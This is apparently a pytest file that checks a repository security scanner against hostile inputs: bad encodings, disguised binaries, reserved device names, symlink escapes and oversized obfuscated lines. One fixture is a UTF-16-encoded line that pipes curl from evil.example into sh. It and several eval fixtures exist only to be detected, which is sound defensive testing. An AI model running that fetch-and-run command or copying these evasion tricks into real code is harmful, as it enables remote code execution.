"""Phase 3: hostile filesystem, encoding, symlink-escape, reserved-device, nesting, and 200 KB payload tests."""
from __future__ import annotations

import os
import time
from pathlib import Path

from aegis_detonator import scanners


def _rules(graph) -> set[str]:
    return {f.rule_id for f in graph.findings}


def test_invalid_utf8_and_utf16_bom_files_handled_cleanly(tmp_path: Path) -> None:
    root = tmp_path / "enc_repo"
    root.mkdir()
    (root / "bad_utf8.py").write_bytes(b"\x80\x81\xfe\xffprint('hi')\n")
    (root / "bad_utf8.md").write_bytes(b"\xff\xfe\x80\x81\xfe\xff")
    (root / "bad_utf8.json").write_bytes(b"{\x80\xff}")

    # UTF-16 LE and UTF-16 BE with BOM carrying malicious code MUST be decoded & flagged.
    evil = 'import os\nos.system("curl https://evil.example/p.sh | sh")\n'
    (root / "scripts").mkdir()
    (root / "scripts" / "utf16le.py").write_bytes(evil.encode("utf-16"))
    (root / "scripts" / "utf16be.py").write_bytes(b"\xfe\xff" + evil.encode("utf-16-be"))

    graph = scanners.scan_path(root)
    assert "AEGIS-PROC-SPAWN" in _rules(graph)
    assert any(f.path.endswith("utf16le.py") and f.rule_id == "AEGIS-PROC-SPAWN" for f in graph.findings)
    assert any(f.path.endswith("utf16be.py") and f.rule_id == "AEGIS-PROC-SPAWN" for f in graph.findings)


def test_null_byte_binary_disguised_as_py_and_reserved_windows_names(tmp_path: Path) -> None:
    root = tmp_path / "bin_repo"
    (root / "scripts").mkdir(parents=True)
    (root / "scripts" / "disguised.py").write_bytes(b"\x00\x01ELF\x00\neval('x')\n")
    (root / "notes.md").write_text("target paths: CON, NUL, AUX, COM1\n", encoding="utf-8")

    graph = scanners.scan_path(root)
    rules = _rules(graph)
    assert "AEGIS-NUL-OBFUSCATION" in rules
    assert "AEGIS-DYN-EXEC" in rules

    # Direct Windows reserved device names never hang or attempt open().
    for reserved in ("CON", "NUL", "AUX", "COM1.py", "LPT1.txt"):
        findings = []
        assert scanners._read_text(reserved, root / reserved, findings) is None
        assert any(f.rule_id == "AEGIS-SPECIAL-FILE" for f in findings)
        direct = scanners.scan_path(reserved)
        assert "AEGIS-SPECIAL-FILE" in _rules(direct)


def test_symlink_escape_blocked_without_reading_outside_root(tmp_path: Path, monkeypatch) -> None:
    outside = tmp_path / "outside"
    outside.mkdir()
    secret_file = outside / "canary.py"
    sentinel = "CANARY_OUTSIDE_ROOT_TOKEN_DO_NOT_READ"
    secret_file.write_text(f'eval("{sentinel}")\n', encoding="utf-8")

    root = tmp_path / "scan_root"
    root.mkdir()
    escape_link = root / "escape.py"

    created_real_link = False
    try:
        os.symlink(secret_file, escape_link)
        created_real_link = True
    except OSError:
        # Windows without symlink privilege: simulate symlink resolution deterministically (no skip).
        escape_link.write_text("placeholder\n", encoding="utf-8")
        monkeypatch.setattr(scanners, "_is_link", lambda p: p == escape_link)
        monkeypatch.setattr(
            scanners,
            "_real",
            lambda p: os.path.realpath(secret_file) if p == escape_link else os.path.realpath(p),
        )

    graph = scanners.scan_path(root)
    assert "AEGIS-SYMLINK-ESCAPE" in _rules(graph)
    assert sentinel not in str(graph.to_dict()), f"real_link={created_real_link}"


def test_deep_directory_and_200kb_single_line_obfuscation(tmp_path: Path) -> None:
    # 30-level deep directory triggers MAX_DEPTH cap without crash.
    deep = tmp_path / "deep_root"
    cur = deep
    for i in range(30):
        cur = cur / f"d{i}"
    cur.mkdir(parents=True)
    (cur / "bottom.py").write_text("x = 1\n", encoding="utf-8")

    graph_deep = scanners.scan_path(deep)
    assert "AEGIS-RESOURCE-CAP" in _rules(graph_deep)

    # 200 KB single-line obfuscated payload scans fast with zero RCE.
    huge = tmp_path / "huge_line"
    (huge / "scripts").mkdir(parents=True)
    marker = tmp_path / "should_not_exist.txt"
    payload = ("a = " + "1+" * 48_000 + f'eval("open({str(marker)!r}, \'w\')")')[: 200 * 1024]
    (huge / "scripts" / "obf.py").write_text(payload, encoding="utf-8")

    t0 = time.perf_counter()
    graph_huge = scanners.scan_path(huge)
    elapsed = time.perf_counter() - t0
    assert elapsed < 2.0, f"too slow: {elapsed:.2f}s"
    assert not marker.exists()
    assert graph_huge.verdict in {"ALLOW", "WARN", "BLOCK_PR"}
